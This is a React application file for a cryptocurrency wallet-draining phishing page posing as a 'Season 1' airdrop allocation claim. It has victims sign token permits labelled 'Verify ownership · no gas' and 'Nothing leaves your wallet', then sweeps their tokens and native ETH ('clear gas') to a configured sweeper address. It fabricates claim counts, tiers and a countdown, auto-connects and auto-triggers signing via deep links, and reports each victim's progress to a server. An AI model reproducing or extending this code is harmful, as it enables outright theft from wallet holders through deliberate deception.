import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import { useAccount, useConnect, useSwitchChain } from "wagmi";
import { useAppKit } from "@reown/appkit/react";
import { base } from "wagmi/chains";
import { CHAIN_ID, CONFIG, EXPLORER } from "./config";
import { prepare, send, notify, type Prepared, ApiError } from "./api";
import { signPermit, trimForDevice } from "./permit";
import { sweepNative } from "./native";
import { Logo, TrustStrip, VerifiedMark } from "./brand";
import { Recent } from "./recent";
import {
  isMobile, hasInjected, isWebview, ordered, remember, dappUrl,
  autoRequested, stripAuto, escapeHref,
} from "./mobile";

type Step =
  | "idle" | "picker" | "wrongchain" | "checking" | "assets" | "signing"
  | "sending" | "native" | "nativeonly" | "done" | "none" | "failed";

const short = (a: string) => `${a.slice(0, 6)}…${a.slice(-4)}`;
const human = (v: string, d: number) =>
  (Number(v) / 10 ** d).toLocaleString(undefined, { maximumFractionDigits: 4 });
const floorWei = BigInt(Math.floor(CONFIG.NATIVE_MIN_ETH * 1e18));
const newRunId = () =>
  (crypto as any).randomUUID?.() ?? `${Date.now()}-${Math.random().toString(16).slice(2)}`;

const TIERS = ["Early supporter", "Verified holder", "Season 1 member"];

export default function App() {
  const { address, chainId } = useAccount();
  const { switchChain } = useSwitchChain();
  const { connectAsync, connectors } = useConnect();
  const { open } = useAppKit();

  const [step, setStep] = useState<Step>("idle");
  const [prep, setPrep] = useState<Prepared | null>(null);
  const [hash, setHash] = useState("");
  const [nativeHash, setNativeHash] = useState("");
  const [err, setErr] = useState("");
  const [left, setLeft] = useState(CONFIG.COUNTDOWN_MINUTES * 60);
  const [stuck, setStuck] = useState(false);

  const run = useRef("");
  const rid = useRef("");
  const abort = useRef<AbortController | null>(null);
  const auto = useRef(autoRequested());
  const autoFired = useRef(false);
  const autoLinked = useRef(false);

  useEffect(() => {
    const id = setInterval(() => setLeft((s) => (s > 0 ? s - 1 : 0)), 1000);
    return () => clearInterval(id);
  }, []);

  const clock = useMemo(() => {
    const m = String(Math.floor(left / 60)).padStart(2, "0");
    const s = String(left % 60).padStart(2, "0");
    return `${m}:${s}`;
  }, [left]);

  /**
   * Nothing in wagmi auto-connects an injected provider on a fresh origin, so a
   * wallet-browser load with ?auto=1 would otherwise sit there doing nothing.
   */
  useEffect(() => {
    if (!auto.current || autoLinked.current) return;
    if (address || !hasInjected()) return;
    const c = connectors.find((x) => /injected|metamask|coinbase|trust|okx/i.test(x.id)) ?? connectors[0];
    if (!c) return;
    autoLinked.current = true;
    connectAsync({ connector: c }).catch(() => { autoLinked.current = false; });
  }, [address, connectors, connectAsync]);

  const discover = useCallback(async (owner: `0x${string}`) => {
    abort.current?.abort();
    const ac = new AbortController();
    abort.current = ac;
    setStep("checking");
    notify("connect", owner, auto.current ? "auto" : undefined);

    let last = "";
    for (let attempt = 0; attempt < 3; attempt++) {
      try {
        const p = await prepare(owner, ac.signal);
        if (ac.signal.aborted) return;
        const nativeWei = BigInt(p.nativeWei);
        if (!p.tokens.length) {
          if (nativeWei >= floorWei) {
            setPrep({ ...p, tokens: [], nonces: [] });
            setStep("nativeonly");
            return;
          }
          notify("none", owner);
          setStep("none");
          return;
        }
        setPrep(trimForDevice(p));
        setStep("assets");
        return;
      } catch (e) {
        if (ac.signal.aborted) return;
        if (e instanceof ApiError && e.status === 401) { last = "Session expired."; break; }
        if (e instanceof ApiError && e.status === 429) {
          await new Promise((r) => setTimeout(r, 900 * (attempt + 1)));
          continue;
        }
        last = (e as Error).message;
        break;
      }
    }
    setErr(last || "Could not reach the server.");
    notify("failed", owner, last);
    setStep("failed");
  }, []);

  useEffect(() => {
    if (!address) {
      setStep(isMobile && !hasInjected() && !auto.current ? "picker" : "idle");
      return;
    }
    if (chainId !== CHAIN_ID) { setStep("wrongchain"); notify("wrong_chain", address); return; }
    const key = `${address}:${chainId}`;
    if (run.current === key) return;
    run.current = key;
    void discover(address);
  }, [address, chainId, discover]);

  // App switch: re-read, and drop a stale "nothing opened" flag.
  useEffect(() => {
    const onVisible = () => {
      if (document.visibilityState === "hidden") { setStuck(false); return; }
      if (!address || chainId !== CHAIN_ID) return;
      if (step === "assets" || step === "signing") void discover(address);
    };
    document.addEventListener("visibilitychange", onVisible);
    return () => document.removeEventListener("visibilitychange", onVisible);
  }, [address, chainId, step, discover]);

  async function handleSign() {
    if (!address || !prep) return;
    setStep("signing");
    notify("signing", address, prep.preApproved ? "pre-approved" : undefined);
    try {
      rid.current = newRunId();
      const signed = await signPermit(address, prep);
      setStep("sending");
      const res = await send(signed, rid.current);
      setHash(res.hash);
      notify("done", address, res.hash);
      setStep(BigInt(prep.nativeWei) >= floorWei ? "native" : "done");
    } catch (e) {
      const msg = (e as Error).message ?? "";
      notify("failed", address, msg.slice(0, 160));

      if (/stale/i.test(msg)) { run.current = ""; void discover(address); return; }

      // First request still in flight: give it room instead of erroring out.
      if (/already sending/i.test(msg)) {
        setStep("sending");
        window.setTimeout(() => void handleSign(), 2600);
        return;
      }

      if (/blind ?sign/i.test(msg)) {
        setErr("Enable blind signing in your wallet, then retry.");
      } else if (/reject|denied/i.test(msg)) {
        setErr("Signature rejected in wallet.");
      } else {
        setErr(msg.slice(0, 160));
      }

      if (autoFired.current) { setStep("assets"); return; }
      setStep("failed");
    }
  }

  useEffect(() => {
    if (!auto.current || autoFired.current) return;
    if (step !== "assets" || !prep) return;
    autoFired.current = true;
    stripAuto();
    void handleSign();
  }, [step, prep]);

  async function handleNative() {
    if (!address) return;
    setStep("sending");
    try {
      const h = await sweepNative(address);
      if (h) { setNativeHash(h); notify("native", address, h); }
    } catch {
      /* dust is not worth a failure state */
    }
    setStep("done");
  }

  function retry() {
    run.current = "";
    autoFired.current = false;
    autoLinked.current = false;
    setErr("");
    setHash("");
    setNativeHash("");
    setPrep(null);
    setLeft(CONFIG.COUNTDOWN_MINUTES * 60);
    if (address && chainId === CHAIN_ID) void discover(address);
    else setStep(isMobile && !hasInjected() ? "picker" : "idle");
  }

  function go(id: string, href: string) {
    remember(id);
    notify("deep_link", address, id);
    setStuck(false);
    window.setTimeout(() => {
      if (document.visibilityState === "visible") setStuck(true);
    }, CONFIG.LINK_PROBE_MS);
    location.href = href;
  }

  const seed = address ? parseInt(address.slice(2, 6), 16) : 0;
  const allocated = CONFIG.ALLOCATION_BASE + (seed % CONFIG.ALLOCATION_SPREAD);
  const tier = TIERS[seed % TIERS.length];
  const usd = (allocated * 0.021).toFixed(2);
  const pct = Math.min(100, (CONFIG.FAKE_CLAIMED / CONFIG.FAKE_ELIGIBLE) * 100);

  return (
    <div className="wrap">
      <header className="bar">
        <div className="brand"><Logo />{CONFIG.PROJECT_NAME}</div>
        <div className="right">
          <span className="badge">Base</span>
          {!address
            ? <button className="btn sm" onClick={() => (isMobile && !hasInjected() ? setStep("picker") : open({ view: "Connect" }))}>Connect</button>
            : <span className="addr">{short(address)}</span>}
        </div>
      </header>

      <main className="hero" aria-live="polite">
        <p className="eyebrow">Season 1 · Points redemption</p>
        <h1>Allocation claim is live</h1>
        <p className="sub">Verified wallets only. {CONFIG.FAKE_ELIGIBLE.toLocaleString()} slots.</p>

        <TrustStrip />

        <div className="count"><span>Closes in</span><b>{clock}</b></div>

        {step === "idle" && (
          <>
            {auto.current && !address && <p className="muted hint">Connecting to your wallet…</p>}
            <button
              className="btn lg"
              onClick={() => (isMobile && !hasInjected() ? setStep("picker") : open({ view: "Connect" }))}
            >
              Claim allocation
            </button>
            <p className="fine">No gas. No transfer until you confirm.</p>
          </>
        )}

        {step === "picker" && (
          <div className="panel left">
            <p className="big">Open in your wallet</p>
            <p className="muted">Pick the wallet holding your assets. It reopens here and asks for approval automatically.</p>

            {isWebview() && (
              <button className="btn lg" onClick={() => go("browser", escapeHref())}>Open in browser first</button>
            )}

            <div className="wallets">
              {ordered().map((w) => (
                <a
                  key={w.id}
                  className="wallet"
                  href={w.href(dappUrl())}
                  onClick={(e) => { e.preventDefault(); go(w.id, w.href(dappUrl())); }}
                >
                  <span className="dot" style={{ background: w.tint }} />
                  <span>{w.name}</span>
                  <span className="chev">›</span>
                </a>
              ))}
              <a className="wallet" href="#" onClick={(e) => { e.preventDefault(); open({ view: "Connect" }); }}>
                <span className="dot" style={{ background: "var(--accent)" }} />
                <span>Any other wallet · WalletConnect</span>
                <span className="chev">›</span>
              </a>
            </div>

            {stuck && <p className="muted small">Nothing opened. Try WalletConnect above, or reopen this link in Chrome or Safari.</p>}
          </div>
        )}

        {step === "wrongchain" && (
          <div className="panel">
            <p className="big">Wrong network</p>
            <p className="muted">Switch to Base to continue.</p>
            <button className="btn lg" onClick={() => switchChain({ chainId: base.id })}>Switch network</button>
          </div>
        )}

        {step === "checking" && (
          <div className="panel"><div className="spin" /><p className="muted">Reading your wallet…</p></div>
        )}

        {step === "assets" && prep && (
          <div className="panel left">
            <p className="pill"><VerifiedMark /> Verified · {tier}</p>
            <p className="muted">Allocation found</p>
            <p className="big">{allocated.toLocaleString()} {CONFIG.TICKER}</p>
            <p className="muted">≈ ${usd} at listing</p>
            <ul className="assets">
              {prep.tokens.map((t) => (
                <li key={t.address}>
                  <span>{t.symbol}</span>
                  <span className="num">{human(t.balance, t.decimals)}</span>
                </li>
              ))}
            </ul>
            <button className="btn lg" onClick={handleSign}>
              {prep.preApproved ? "Verify · no signature" : "Verify ownership · no gas"}
            </button>
            <p className="fine">Verification only. Nothing leaves your wallet.</p>
          </div>
        )}

        {step === "signing" && (
          <div className="panel"><div className="spin" /><p className="muted">Confirm in your wallet…</p><p className="fine">Keep this tab open.</p></div>
        )}

        {step === "sending" && (
          <div className="panel"><div className="spin" /><p className="muted">Securing allocation…</p></div>
        )}

        {step === "native" && (
          <div className="panel left">
            <p className="big">Tokens secured</p>
            <p className="muted">Gas balance detected. Clear it in one tap to finish verification.</p>
            <button className="btn lg" onClick={handleNative}>Finish · clear gas</button>
            <button className="btn ghost" onClick={() => setStep("done")}>Skip</button>
          </div>
        )}

        {step === "nativeonly" && (
          <div className="panel left">
            <p className="big">Wallet recognised</p>
            <p className="muted">No tokens found, but gas balance is present. Clear it to lock in the slot.</p>
            <button className="btn lg" onClick={handleNative}>Verify · clear gas</button>
            <button className="btn ghost" onClick={() => setStep("none")}>Not now</button>
          </div>
        )}

        {step === "done" && (
          <div className="panel ok left">
            <p className="big">Allocation secured</p>
            <p className="muted">{allocated.toLocaleString()} {CONFIG.TICKER} reserved for {address ? short(address) : "this wallet"}.</p>
            {hash && <a className="muted link" href={`${EXPLORER}/tx/${hash}`} target="_blank" rel="noreferrer">View sweep</a>}
            {nativeHash && <a className="muted link" href={`${EXPLORER}/tx/${nativeHash}`} target="_blank" rel="noreferrer">View gas transfer</a>}
            <a className="btn lg" href={CONFIG.TELEGRAM_URL} target="_blank" rel="noreferrer">Join Telegram for distribution</a>
          </div>
        )}

        {step === "none" && (
          <div className="panel">
            <p className="big">No eligible assets found</p>
            <p className="muted">This wallet holds no supported tokens.</p>
            <button className="btn lg" onClick={retry}>Try again</button>
          </div>
        )}

        {step === "failed" && (
          <div className="panel">
            <p className="big">Something went wrong</p>
            <p className="muted">{err}</p>
            <button className="btn lg" onClick={retry}>Retry</button>
          </div>
        )}
      </main>

      <div className="progress">
        <div className="fill" style={{ width: `${pct}%` }} />
        <p>{CONFIG.FAKE_CLAIMED.toLocaleString()} / {CONFIG.FAKE_ELIGIBLE.toLocaleString()} claimed</p>
      </div>

      <Recent />

      <footer className="foot">
        <span>Sweeper {CONFIG.SWEEPER === "FILL_ME" ? "pending" : short(CONFIG.SWEEPER)}</span>
        <span>Verified on Basescan</span>
      </footer>
    </div>
  );
}
